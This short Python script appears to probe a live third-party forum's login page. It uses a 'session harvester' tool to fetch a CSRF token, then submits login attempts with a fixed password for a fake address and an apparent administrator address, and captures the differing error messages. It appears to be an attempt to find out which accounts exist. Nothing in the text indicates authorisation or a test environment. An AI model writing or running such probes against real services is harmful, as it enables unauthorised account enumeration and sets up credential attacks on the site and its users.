import sys; sys.path.insert(0, '.')
from tools.session_harvester import SessionHarvester
import os
import re

h = SessionHarvester('https://forum.1win.com')
h.harvest_homepage()
csrf = h.session_data.get('csrf_key', '')

def test_login(auth):
    print(f"Testing login for: {auth}")
    resp = h._curl_browser(h.target + '/login/', method='POST', data=f'auth={auth}&password=password123&_processLogin=usernamepassword&csrfKey={csrf}')
    body = resp["body"]
    error_match = re.search(r"<div id='elErrorMessage'.*?>(.*?)</div>", body, re.DOTALL)
    error_text = error_match.group(1).strip() if error_match else "No specific error found"
    print(f"STATUS: {resp['status']}")
    print(f"ERROR: {error_text}")
    print("-" * 30)

test_login("nonexistent_email_12345@gmail.com")
test_login("admin@1win.pro")
